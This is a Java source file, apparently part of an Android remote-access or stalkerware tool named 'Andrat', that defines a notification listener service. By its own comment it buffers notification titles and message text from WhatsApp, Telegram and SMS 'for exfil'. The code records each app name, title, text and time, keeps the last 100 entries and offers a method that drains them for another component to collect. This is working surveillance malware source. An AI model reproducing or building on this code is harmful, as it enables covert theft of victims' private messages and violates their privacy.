package com.andrat.tracker;

import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import java.util.*;

/** Buffers notification titles/text (WhatsApp, Telegram, SMS previews...) for exfil. */
public class AndratNotificationListener extends NotificationListenerService {
    private static final List<String> EVENTS = Collections.synchronizedList(new ArrayList<>());

    public static List<String> drainEvents() {
        synchronized (EVENTS) {
            List<String> copy = new ArrayList<>(EVENTS);
            EVENTS.clear();
            return copy;
        }
    }

    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            android.os.Bundle extras = sbn.getNotification().extras;
            String title = String.valueOf(extras.getCharSequence("android.title", ""));
            String text = String.valueOf(extras.getCharSequence("android.text", ""));
            if (text.isEmpty()) text = String.valueOf(extras.getCharSequence("android.bigText", ""));
            String entry = sbn.getPackageName() + " | " + title + " | " + text
                + " @ " + new java.util.Date(sbn.getPostTime());
            synchronized (EVENTS) {
                EVENTS.add(entry);
                if (EVENTS.size() > 100) EVENTS.remove(0);
            }
        } catch (Exception ignored) {}
    }

    @Override public void onNotificationRemoved(StatusBarNotification sbn) {}
}
